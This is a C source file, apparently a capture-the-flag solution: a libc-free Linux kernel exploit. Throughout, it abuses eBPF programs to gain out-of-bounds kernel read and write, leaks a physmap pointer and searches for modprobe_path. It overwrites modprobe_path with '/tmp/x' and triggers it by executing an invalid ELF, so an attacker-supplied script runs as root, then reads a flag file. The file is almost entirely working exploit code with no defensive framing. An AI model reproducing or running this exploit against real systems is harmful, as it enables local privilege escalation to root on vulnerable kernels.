// Minimal exploit without libc - Direct calculation approach
#include <stdint.h>
#include <linux/bpf.h>

// Raw syscalls
static long syscall3(long n, long a, long b, long c) {
    long ret;
    __asm__ volatile("syscall" : "=a"(ret) : "a"(n), "D"(a), "S"(b), "d"(c) : "rcx", "r11", "memory");
    return ret;
}
static long syscall1(long n, long a) {
    long ret;
    __asm__ volatile("syscall" : "=a"(ret) : "a"(n), "D"(a) : "rcx", "r11", "memory");
    return ret;
}
static int my_strlen(const char *s) {
    int len = 0;
    while (s[len]) len++;
    return len;
}
static void write_str(const char *s) {
    syscall3(1, 1, (long)s, my_strlen(s));
}
static void write_hex(uint64_t v) {
    char buf[20];
    int i = 18;
    buf[19] = 0;
    buf[i--] = '\n';
    do {
        int d = v & 0xf;
        buf[i--] = d < 10 ? '0' + d : 'a' + d - 10;
        v >>= 4;
    } while (v && i >= 0);
    write_str(&buf[i+1]);
}

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;
int bpf_(int c, union bpf_attr *a) { return syscall3(321, c, (long)a, sizeof(*a)); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a);
}
int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a);
}
int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a);
}
int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a);
}
int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a);
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

// Cache for OOB read program - reuse to avoid BPF resource exhaustion
int cached_read_fd = -1;
int64_t cached_read_off = 0x7FFFFFFFFFFFFFFFLL;

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);

    // Try to reuse cached program if same offset
    int fd;
    if (off == cached_read_off && cached_read_fd >= 0) {
        fd = cached_read_fd;
    } else {
        // Close old cached program
        if (cached_read_fd >= 0) syscall1(3, cached_read_fd);
        fd = oob_read_prog(off);
        if (fd < 0) return 0;
        cached_read_fd = fd;
        cached_read_off = off;
    }

    prog_r(fd);
    map_l(&k, v);
    return v[1];
}

// Batched read - read multiple pages with one program
void batch_read_pages(int64_t base_off, int64_t *offsets, uint64_t *results, int count) {
    for (int i = 0; i < count; i++) {
        results[i] = arb_read(base_off + offsets[i]);
    }
}
void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); syscall1(3, fd);
}

// Check for "/sbin/mo" pattern - modprobe_path
// "/sbin/mo" little-endian = 0x6f6d2f6e6962732f
int is_modprobe(uint64_t v) {
    return v == 0x6f6d2f6e6962732fULL;
}
// Fallback: just "/sbin" check (5 bytes) for debugging
int is_sbin(uint64_t v) {
    char *c = (char*)&v;
    return c[0]=='/' && c[1]=='s' && c[2]=='b' && c[3]=='i' && c[4]=='n';
}

void _start() {
    write_str("GO\n");

    mfd = map_c();
    if (mfd < 0) { write_str("MAPFAIL\n"); syscall1(60, 1); }

    uint64_t t = arb_read(0);
    write_str("T"); write_hex(t);
    if (t == 0) { write_str("FAIL\n"); syscall1(60, 1); }

    // Leak physmap pointer from BPF map metadata
    uint64_t pptr = 0;
    uint64_t our_phys = 0;

    for (int64_t off = -0x200; off < 0x100 && !pptr; off += 8) {
        uint64_t v = arb_read(off);
        if (v < 0xffff000000000000ULL) continue;
        uint64_t high16 = v >> 48;
        uint64_t nib = (v >> 44) & 0xf;
        if (high16 == 0xffff && nib >= 8 && nib <= 0xc) {
            pptr = v;
            our_phys = v & 0xFFFFFFF;
        }
    }
    write_str("P"); write_hex(our_phys);

    int found = 0;

    if (our_phys) {
        int64_t mp_off = 0;
        uint64_t v;

        // Search for modprobe_path - fast search with one offset
        for (int64_t kbase = 0x1000000; kbase <= 0x5000000 && !mp_off; kbase += 0x200000) {
            int64_t off = (int64_t)(kbase + 0x10be158) - (int64_t)our_phys;
            v = arb_read(off);
            if (is_modprobe(v)) mp_off = off;
        }

        if (mp_off) {
            arb_write(mp_off, 0x782f706d742fULL);
            found = 1;
        }
    }

done:
    if (found) {
        write_str("EXEC\n");
        // Execute /tmp/p which is an invalid ELF to trigger modprobe
        char cmd[] = "/tmp/p";
        char *argv[] = {cmd, 0};
        char *envp[] = {0};
        int ret = syscall3(59, (long)cmd, (long)argv, (long)envp);
        write_str("RET"); write_hex((uint64_t)(long)ret);

        // Small delay via busy loop - give modprobe time to run
        for (volatile int i = 0; i < 10000000; i++);

        // Try reading flag
        write_str("FLAG:\n");
        char buf[256];

        // Try /tmp/f (created by /tmp/x)
        int fd = syscall3(2, (long)"/tmp/f", 0, 0);
        if (fd >= 0) {
            int n = syscall3(0, fd, (long)buf, 255);
            if (n > 0) syscall3(1, 1, (long)buf, n);
            syscall1(3, fd);
        }
    }

    if (!found) write_str("NF\n");
    write_str("D\n");
    syscall1(60, 0);
}
